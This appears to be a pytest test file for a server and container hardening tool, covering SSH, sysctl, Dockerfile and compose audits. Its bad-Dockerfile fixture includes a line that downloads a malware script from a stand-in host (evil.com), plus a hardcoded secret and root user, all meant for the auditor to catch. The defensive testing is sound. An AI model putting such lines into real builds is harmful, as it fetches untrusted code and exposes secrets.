import sys, os; sys.path.insert(0, os.path.dirname(__file__))
import pytest
from hardening import *

def test_container_config():
    config = ContainerConfig(image="nginx:1.25")
    dockerfile = config.generate_dockerfile()
    assert "FROM nginx:1.25" in dockerfile
    assert "USER nonroot" in dockerfile
    run_cmd = config.generate_run_command()
    assert "--read-only" in run_cmd
    assert "--cap-drop ALL" in run_cmd
    assert "--security-opt no-new-privileges:true" in run_cmd

def test_hardening_checklist():
    basic = ServerHardening.get_checklist(HardeningLevel.BASIC)
    assert len(basic) > 5
    paranoid = ServerHardening.get_checklist(HardeningLevel.PARANOID)
    assert len(paranoid) > 3

def test_ssh_audit_good():
    good_config = """
    PermitRootLogin no
    PasswordAuthentication no
    PubkeyAuthentication yes
    MaxAuthTries 3
    X11Forwarding no
    """
    issues = ServerHardening.audit_ssh_config(good_config)
    high_issues = [i for i in issues if i.get("severity") == "high"]
    assert len(high_issues) == 0

def test_ssh_audit_bad():
    bad_config = """
    PermitRootLogin yes
    PasswordAuthentication yes
    MaxAuthTries 10
    """
    issues = ServerHardening.audit_ssh_config(bad_config)
    assert len(issues) > 0
    assert any(i["directive"] == "PermitRootLogin" for i in issues)

def test_sysctl_audit():
    good_sysctl = """
    net.ipv4.ip_forward = 0
    net.ipv4.conf.all.rp_filter = 1
    kernel.randomize_va_space = 2
    """
    issues = ServerHardening.audit_sysctl(good_sysctl)
    insecure = [i for i in issues if i["status"] == "insecure"]
    assert len(insecure) == 0

def test_dockerfile_audit():
    bad_dockerfile = """
    FROM ubuntu:latest
    USER root
    ENV API_KEY=secret123
    RUN apt-get update && apt-get install -y curl
    ADD https://evil.com/malware.sh /tmp/
    """
    issues = ContainerAuditor.audit_dockerfile(bad_dockerfile)
    assert len(issues) >= 3
    assert any(i["severity"] == "critical" for i in issues)
    assert any("root" in i["issue"] for i in issues)

def test_compose_audit():
    bad_compose = """
    services:
      app:
        image: myapp
        privileged: true
        network_mode: host
        environment:
          - DB_PASSWORD=secret
    """
    issues = ContainerAuditor.audit_compose(bad_compose)
    assert len(issues) >= 3
    assert any(i["severity"] == "critical" for i in issues)
